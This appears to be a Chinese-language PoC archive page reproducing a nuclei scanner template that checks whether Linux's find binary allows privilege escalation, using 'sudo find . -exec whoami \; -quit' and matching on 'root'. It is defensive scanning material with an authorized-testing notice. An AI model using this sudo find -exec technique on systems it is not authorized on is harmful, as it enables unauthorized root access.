---
title: 'privesc-find: find - Privilege Escalation'
cve: ''
severity: 高危
type: ''
vendor: ''
product: privesc-find
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-find.yaml
biupoc_url: https://poc.biu.life/ti/ppdafjh7KllwxeZCmvwRf1C2-zSMTQjC5QEyzcZDExhnhChCcylnJEN7Aao6O-mVC9_uJHjR2yvG1eFZXQ
references:
- https://gtfobins.github.io/gtfobins/find/
- https://www.hackingarticles.in/linux-for-pentester-find-privilege-escalation/
- https://medium.com/@kiptryin/escalating-privileges-with-suid-enabled-find-a-practical-example-579f0bc617da
- https://delinea.com/blog/linux-privilege-escalation
- https://swisskyrepo.github.io/InternalAllTheThings/redteam/escalation/linux-privilege-escalation/
- https://github.com/Divinemonk/linux_privesc_cheatsheet
- https://reboare.gitbooks.io/booj-security/content/general-linux/privilege-escalation.html
- https://medium.com/@notfo/linux-privilege-escalation-tryhackme-812681d8c4a8
---

# privesc-find: find - Privilege Escalation

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ppdafjh7KllwxeZCmvwRf1C2-zSMTQjC5QEyzcZDExhnhChCcylnJEN7Aao6O-mVC9_uJHjR2yvG1eFZXQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：privesc-find
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The find command in Linux is used to search for files and directories in a directory hierarchy based on various criteria such as name, type, size, and permissions. It is a powerful tool for locating files and performing operations on them, such as executing commands or applying changes.

## PoC

```yaml
id: privesc-find

info:
  name: find - Privilege Escalation
  author: daffainfo
  severity: high
  description: |
    The find command in Linux is used to search for files and directories in a directory hierarchy based on various criteria such as name, type, size, and permissions. It is a powerful tool for locating files and performing operations on them, such as executing commands or applying changes.
  reference:
    - https://gtfobins.github.io/gtfobins/find/
  metadata:
    verified: true
    max-request: 3
  tags: code,linux,find,privesc,local

self-contained: true
code:
  - engine:
      - sh
      - bash
    source: |
      whoami

  - engine:
      - sh
      - bash
    source: |
      find . -exec whoami \; -quit

  - engine:
      - sh
      - bash
    source: |
      sudo find . -exec whoami \; -quit

    matchers-condition: and
    matchers:
      - type: word
        part: code_1_response
        words:
          - "root"
        negative: true

      - type: dsl
        dsl:
          - 'contains(code_2_response, "root")'
          - 'contains(code_3_response, "root")'
        condition: or
# digest: 4a0a004730450221009f0975cdc87b2a4717ac1f0c87b0f15298372d24eba0faa1a4e2e550bc001b1002205af97012350dbc2fd27ebf70643eb37c77bb7bd7b14f15e5c44e29f352a4e8c8:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_privesc-find-find-privilege-escalation.yaml`](../../pocs/2025/2025_privesc-find-find-privilege-escalation.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-find.yaml
- https://gtfobins.github.io/gtfobins/find/
- https://www.hackingarticles.in/linux-for-pentester-find-privilege-escalation/
- https://medium.com/@kiptryin/escalating-privileges-with-suid-enabled-find-a-practical-example-579f0bc617da
- https://delinea.com/blog/linux-privilege-escalation
- https://swisskyrepo.github.io/InternalAllTheThings/redteam/escalation/linux-privilege-escalation/
- https://github.com/Divinemonk/linux_privesc_cheatsheet
- https://reboare.gitbooks.io/booj-security/content/general-linux/privilege-escalation.html
- https://medium.com/@notfo/linux-privilege-escalation-tryhackme-812681d8c4a8
